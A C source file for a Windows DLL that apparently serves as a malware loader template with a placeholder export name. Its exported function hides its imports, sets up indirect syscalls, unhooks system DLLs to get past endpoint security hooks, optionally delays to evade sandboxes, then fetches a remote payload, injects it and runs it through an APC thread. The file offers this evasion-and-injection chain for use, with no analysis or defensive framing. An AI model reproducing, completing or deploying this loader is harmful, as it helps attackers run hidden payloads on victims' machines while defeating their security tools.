#include "structs.h"
#include "Helper.h"
#include "HellsHall.h"
#include "Options.h"

#ifdef _DEBUG
#include <stdio.h>
#endif


NTAPI_FUNC g_Nt = { 0 };
API_LOADER g_API = { 0 };
MODULE_HANDLE_LIST g_Modules = { 0 };


extern __declspec(dllexport) int $FuncName() {

	HANDLE		hProcess = (HANDLE)-1,	// local process
		hThread = NULL;
	PBYTE pFetchedPayload = NULL;
	DWORD dwSize = 0;
	ULONG_PTR uParameter = 0; //optional parameter
	PBYTE pInjectedPayload = NULL;
	//converting to SIZE_T because syscall does not let DWORD or typecast in it for some reason
	SIZE_T		sSize = NULL;


#ifdef _DEBUG
	//PrintHashes(); //used to debug hash matching
#endif
// 	if (!IsDomainJoined()) {
// #ifdef _DEBUG
// 		////printf("Domain not joined\n");
// #endif
// 		return 0;
// 	}
#ifdef _DEBUG

	//printf("[#] Press <Enter> To Start The Program ... ");
	//getchar();

#endif

	// Setup global structs
	if (!InitModuleList(&g_Modules)) {
		return -1;
	}
	if (!InitAPILoader(&g_API, &g_Modules)) {
		return -1;
	}

	// Add fake imports to the IAT
	IatCamouflage();

	// initializing the used syscalls
	if (!InitializeNtSyscalls(&g_Nt)) {
#ifdef _DEBUG
		//printf("[!] Failed To Initialize The Specified Indirect-Syscalls \n");
#endif
		return -1;
	}
#ifdef DELAY
#ifdef _DEBUG
	printf("Delaying for %f seconds", fDelayTime * 60);
#endif // DEBUG
	DelayExecution(fDelayTime, &g_Nt);
#ifdef _DEBUG
	printf("[+] Delay complete, unhooking Dlls.\n");
#endif
#endif // DELAY
	if (!UnhookAllDllsViaKnownDllsDir(&g_Nt)) {
#ifdef _DEBUG
		//printf("[!] Failed To Unhook All Dlls \n");
#endif
		return -1;
	}
#ifdef _DEBUG
	//printf("\t[+] Dlls unhooked.\n");
	//printf("[+]Fetching payload...\n");
#endif
	if (!FetchPayload(&pFetchedPayload, &sSize)) {
#ifdef _DEBUG
		//printf("[!] Failed to fetch payload\n");
#endif
		return -1;
	}
#ifdef _DEBUG
	//printf("Payload loaded %llu bytes at address:0x%p\n", sSize,pFetchedPayload);
#endif

#ifdef _DEBUG
	//printf("[#] Press <Enter> To Inject Payload ... ");
	//getchar();
#endif

	if (!InjectPayload(pFetchedPayload, sSize, &pInjectedPayload)) {
#ifdef _DEBUG
		//printf("[!] Failed To InjectPayload \n");
#endif
		return -1;
	}
#ifdef _DEBUG
	//printf("[#] Press <Enter> To Execute The Payload ... ");
	//getchar();

	//printf("Running...\n\n");
#endif

	//Payload Execution - Creates Alertable Thread and runs APC
	if (!Run(hThread, hProcess, &pInjectedPayload, uParameter, TRUE)) {
		return -1;
		return -1;
	}
#ifdef _DEBUG
	//printf("[#] Press <Enter> To Quit ... ");
	//getchar();
#endif

}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD dwReason, LPVOID lpReserved) {

	switch (dwReason) {

	case DLL_PROCESS_ATTACH: {
#ifdef _DEBUG
		MessageBoxA(NULL, "Hello World!", "Hello World!", MB_OK);
#endif
		break;
	}

	case DLL_THREAD_ATTACH:
	case DLL_THREAD_DETACH:
	case DLL_PROCESS_DETACH:
		break;
	}

	return TRUE;
}
